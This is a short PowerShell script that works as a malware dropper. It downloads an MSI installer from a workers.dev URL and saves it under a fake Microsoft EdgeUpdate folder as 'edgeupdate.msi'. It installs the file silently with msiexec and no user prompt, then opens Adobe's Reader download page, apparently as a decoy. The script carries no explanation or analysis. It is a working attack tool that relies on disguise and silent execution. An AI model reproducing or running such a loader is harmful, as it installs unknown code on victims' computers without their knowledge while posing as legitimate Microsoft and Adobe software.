

$ErrorActionPreference = 'Stop'


$msiUrl = "https://wispy-star-1ba3.tune8189.workers.dev/ClientSetupBadv.msi"
$pdfUrl = "https://get.adobe.com/reader/"


$dropDir  = Join-Path $env:LOCALAPPDATA "Microsoft\EdgeUpdate"
$msiPath  = Join-Path $dropDir "edgeupdate.msi"


try {
    if (-not (Test-Path $dropDir)) {
        New-Item -ItemType Directory -Path $dropDir -Force | Out-Null
    }

    
    $req = [System.Net.HttpWebRequest]::Create($msiUrl)
    $req.Method     = "GET"
    $req.UserAgent  = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
    $req.Timeout    = 30000   

    $resp = $req.GetResponse()
    if ([int]$resp.StatusCode -ne 200) { throw "HTTP $($resp.StatusCode)" }

    $stream = $resp.GetResponseStream()
    $mem    = New-Object System.IO.MemoryStream
    $buf    = New-Object byte[] 65536
    while (($read = $stream.Read($buf, 0, $buf.Length)) -gt 0) {
        $mem.Write($buf, 0, $read)
    }
    $stream.Close(); $resp.Close()

    
    [System.IO.File]::WriteAllBytes($msiPath, $mem.ToArray())
}
catch {
    exit 1   
}


Start-Process -FilePath "msiexec.exe" `
              -ArgumentList "/i", "`"$msiPath`"", "/qn", "/norestart" `
              -Wait


Start-Process -FilePath $pdfUrl

exit 0